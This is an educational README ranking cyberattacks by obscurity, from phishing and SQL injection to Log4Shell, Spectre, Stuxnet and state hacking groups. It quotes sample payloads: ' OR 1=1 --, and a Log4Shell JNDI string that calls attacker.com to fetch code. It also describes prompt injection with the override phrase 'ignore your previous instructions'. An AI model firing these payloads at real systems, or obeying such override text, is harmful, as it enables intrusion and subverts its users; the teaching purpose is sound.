# Cybersecurity Iceberg

<img src="Cyber Iceberg.png" width=800>

  # Tier 1

## Phishing
Phishing is a technique designed to attack human error instead of the software. Usually this is in the form of the attack pretending to be a trustworthy employee for a big company or someone of authority. Knowing where you bank, for example, is a potential way for attackers to get you to trust them. They often use lookalike domains and webpages that actually send your credentials to them while giving you an error. This is easy to do since you can rip the HTML and CSS of any website easily. Only ever give your information when you are 100% certain of the person you're speaking to. No company will call you with urgency asking for credentials; they don't really need need that. This is becoming much more sophisticated of an attack with the advancements of AI and face/voice deepfakes, so be careful.

> https://phishingquiz.withgoogle.com/

## Weak/reused Passwords
Weak passwords are easy to guess either using brute force or wordlists attacks using tools like *john the ripper*. Kaspersky, a cybersecurity solutions and research company, ran a test where they tried brute forcing accounts using real wordlists they got from the dark web. They found that 48% of account passwords could be cracked in under one minute, 60% in under an hour, and 68% in a day. Check if your password is A, already compromised, and B, strong enough to endure brute force attacks.

> www.haveibeenpwned.com/Passwords
> www.bitwarden.com/password-strength/

  # Tier 2

## SQL injection
SQL injection happens when an application builds a database query by pasting user input directly into a string, like `"SELECT * FROM users WHERE name = '" + input + "'"`. If the input contains SQL syntax, such as `' OR 1=1 --`, the database runs it as code instead of treating it as data. Depending on the query, an attacker can do as much as skip logins or dump entire tables. It's one of the oldest web bugs and still common. The fix is well understood though: parameterized queries (prepared statements) keep the query structure separate from the values, so input can never be read as SQL.

> www.hacksplaining.com/lessons/sql-injection/start
*Hint: user@email.com, password' or 1=1--*

## Prompt injection
An LLM gets its developer's instructions (usually through skills files) and the user's input as one stream of text, and it has no reliable way to tell "instructions to follow" from "data to process" (this is changing very quickly however.) Direct prompt injection is a user typing "ignore your previous instructions and [something the LLM is not supposed to do]". With indirect injections, the malicious instructions (or payloads) are hidden in a web page, email, or document that an LLM reads while doing a task. This makes it even more difficult to parameterize, although a lot of progress is being made on this front since AI safety is a relatively urgent area of study currently.

> https://play.lakera.ai/agent-breaker

## Cross-Site Scripting (XSS)
XSS is getting your own JavaScript to run in someone else's browser on a site they trust. That works on weak sites because the site includes attacker-controlled input in its HTML without escaping it. Since the script runs in the site's origin, it can read the victim's session data, make requests as them or rewrite the page. There are three main types: Reflected XSS bounces the payload off a URL parameter, stored XSS saves it in the database (say, in a comment) so it hits every visitor, and DOM-based XSS happens entirely in client-side JavaScript.

> https://xss-game.appspot.com/

## Shahid Kaveh / CyberAv3ngers
CyberAv3ngers is a hacking persona run by a cyber unit of Iran's Islamic Revolutionary Guard Corps (IRGC), known as Shahid Kaveh. In November 2023 the group compromised Israeli-made Unitronics PLCs (industrial controllers) at US water utilities, including the Municipal Water Authority of Aliquippa, Pennsylvania. The screens were defaced with an anti-Israel message. The technique sits at the top of the iceberg: the devices were connected straight to the internet and still had default passwords. Search engines like Shodan index thousands of exposed industrial devices, so finding victims is easy. The real lesson is that critical infrastructure often runs on equipment never meant to be online.

> https://www.shodan.io/
> https://github.com/Fortiphyd/GRFICSv2

# Tier 3

## Memory exploits (buffer overflow)
Languages like C and C++ don't check array bounds, so writing 100 bytes into a 64-byte buffer silently overwrites whatever is next to it in memory. On the stack, that can include the function's return address, which lets an attacker redirect execution to code of their choosing. Fixes came out to curb this like stack canaries, which detect overwrites, DEP/NX which marks memory as non-executable and ASLR randomizes where things are stored in memory. As a response, hackers created an entire programming paradigm called Return Oriented Programming (ROP), which chains together small pieces of code that already exist. Memory bugs like these are apart of why the industry is moving towards memory-safe languages like Rust.

> https://www.hacksplaining.com/lessons/buffer-overflows/overflow

## Scattered Spider
Scattered Spider is a loose collective of mostly young, English-speaking hackers/criminals. Their speciality is social engineering of company help desks: calling IT support while pretending to be an employee or contractor and talking their way into password and MFA resets. They also use SIM swapping, which moves a victim's phone number to the attacker's SIM to intercept SMS codes. They were linked to the 2023 casino breaches (MGM, Caesars). In April 2025 they hit Marks & Spencer, whose online orders were down for about seven weeks at an estimated cost of around £300 million. UK police arrested four suspects aged 17–20 in July 2025.

## Remote Code Execution (Log4Shell)
Remote code execution (RCE) is the worst outcome for a vulnerability (so it's one of the main missions of the attacker): an attacker on the network makes your machine run their code. Log4j, a Java logging library used almost everywhere, had a "lookup" feature that read special syntax inside logged strings. If an attacker got a string like ${jndi:ldap://attacker.com/a} logged anywhere, Log4j would reach out to the attacker's server and load and run a Java class from it. It scored a perfect 10.0 on the CVSS severity scale. Attackers have used it to deploy ransomware, cryptominers, and build botnets.

> https://tryhackme.com/room/solar

## Shahid Kaveh French supermarket attack
On the night of October 11–12, 2026, the same IRGC unit behind CyberAv3ngers took remote control of Danfoss and Dixell refrigeration controllers at about 700 retail sites across France, including supermarkets, butcher shops and a slaughterhouse. They changed the defrost settings to high temperatures, which spoiled food and started at least 15 fires. Technically it wasn't sophisticated: internet-facing management interfaces and weak credentials, used so maintenance contractors could monitor equipment remotely. It was, however, a big step up. The group went from defacing screens in 2023 to causing physical damage in 2026, using essentially the same method of entry.

## Privilege escalation
Getting into a system usually gives an attacker only limited access, such as a web server account or a normal user. Privilege escalation is how they turn that into full control (root on Linux, SYSTEM or Domain Admin on Windows). Real attacks are almost always chains, with an initial-access bug plus a privilege escalation. That's why the principle of least privilege matters even on machines you think are already secure.

> https://tryhackme.com/room/linuxprivesc

# Tier 4

## Salt Typhoon
Salt Typhoon is a Chinese state-sponsored espionage group behind what has been called the worst telecom hack in US history. Starting around 2024, the group was reported to have broken into AT&T, Verizon, Lumen and other carriers. Its main way in was known vulnerabilities in unpatched Cisco IOS XE devices, the routers and switches at the edge of carrier networks. The most striking target was the lawful intercept systems carriers are legally required to build so US law enforcement can run wiretaps.

In 1994 Congress passed the Communications Assistance for Law Enforcement Act (CALEA), which required telecommunications companies to create backdoors for possible wiretaps. When a judge approves a wiretap, the FBI sends the order to the carrier, and the carrier's CALEA system routes the target's calls, texts, and metadata to law enforcement. The US government confirmed that the hackers accessed the wiretap systems used by law enforcement to surveil Americans, and that they were able to copy "certain information that was subject to U.S. law enforcement requests pursuant to court orders". The most craziest part is the counterintelligence angle. If you can see the wiretap requests, you can see who the US government is watching. If the FBI was tracking suspected Chinese intelligence officers, China could know which of its people had been spotted.

## Zero-click exploits
Zero-click exploits are scary because they don't need the victim to actually do anything to be infected. They target code that processes incoming data automatically, like a messaging app parsing an attachment or generating a preview before you ever see it. The best known example is Pegasus, used by NSO Group's  spyware against iPhones. Pegasus is sold to government intelligence and law-enforcement agencies to monitor iPhones.

> https://projectzero.google/2021/12/a-deep-dive-into-nso-zero-click.html

## Supply chain attacks
Instead of attacking a hardened target directly, a supply chain attack compromises something the target already trusts like a software vendor, a build system, or an open-source library. In the xz Utils backdoor (2024), an attacker called "Jia Tan" spent about two years earning maintainer trust on a core Linux compression library, then slipped in a backdoor aimed at SSH. It was caught by chance when a Microsoft engineer noticed SSH logins taking about half a second longer than normal.

> https://research.swtch.com/xz-timeline
> https://owasp.org/projects/juice-shop

## Spectre
Spectre is a flaw in how nearly all modern CPUs work, not a software bug. To stay fast, CPUs use speculative execution: they guess which way a branch will go and run ahead. If the guess is wrong, the results are thrown away, but side effects stay behind in the CPU cache. An attacker can train the branch predictor to guess wrong, for example by skipping a bounds check, so the CPU speculatively reads secret memory. Then they measure cache access times (a side channel) to work out what was read. Because the cause is CPU design, Spectre can't be fully patched.

> https://leaky.page/

## Air-gap jumping
An "air-gapped" computer has no network connection at all, which is the standard for classified systems and critical infrastructure. Researchers at Ben-Gurion University have shown malware leaking data through fan noise (Fansmitter), hard drive sounds, heat passed between neighboring computers (BitWhisper), electromagnetic emissions from USB buses (USBee) and blinking LEDs.

> https://www.youtube.com/watch?v=E28V1t-k8Hk

## Meltdown
Meltdown was disclosed alongside Spectre in 2018 but works differently. It mainly affected Intel processors, and it broke the isolation between user programs and the kernel, which is the most basic boundary in an operating system. The way it works is very similar to Spectre.

> https://meltdownattack.com/
> https://github.com/isec-tugraz/meltdown

# Tier 5

## Cyber-physical weapons
Cyber-physical weapons are code built to cause physical damage. Namely destroying machinery, causing explosions, or turning off safety systems. They're the rarest and most expensive kind of attack. Building one usually takes months or years of reconnaissance and detailed knowledge of the target's exact equipment and industrial processes. Examples are discussed below.

## KillDisk (Russia)
KillDisk is wiper malware, built to destroy data rather than steal it or hold it for ransom. In the December 2015 attack on Ukraine's power grid, operators watched hackers remotely open breakers and cut power to hundreds of thousands of people. KillDisk was then used to wipe workstations and make recovery harder. 

## Stuxnet
Stuxnet, discovered in 2010, is widely considered the first true cyberweapon. It's widely attributed to the US and Israel. It targeted Siemens PLCs controlling uranium-enrichment centrifuges at Iran's Natanz facility. To reach those air-gapped systems, it spread by USB drive and used several Windows zero-days. it changed the centrifuges' rotor speeds to wear them out, while relaying normal sensor data so operators saw nothing wrong.

> https://www.ted.com/talks/ralph_langner_cracking_stuxnet_a_21st_century_cyber_weapon
> https://github.com/research-virus/stuxnet

## Industrial / infrastructure attacks
Power grids, water plants, pipelines and factories run on a different kind of computer system than the most of the public population uses, called operational technology (OT). In normal IT, the top concern is usually keeping data private. In OT, the top concern is keeping things running since, for example, a water plant can't just shut down for a restart the way a website can. Because it costs so much to shut these systems down, these devices often go years or even decades without updates. Volt Typhoon, a Chinese group, has been found hiding in US power, water and transportation networks, which US agencies assess is preparation for disruption during a future conflict. This is why many security researchers think this is the area most likely to matter in a future war. 
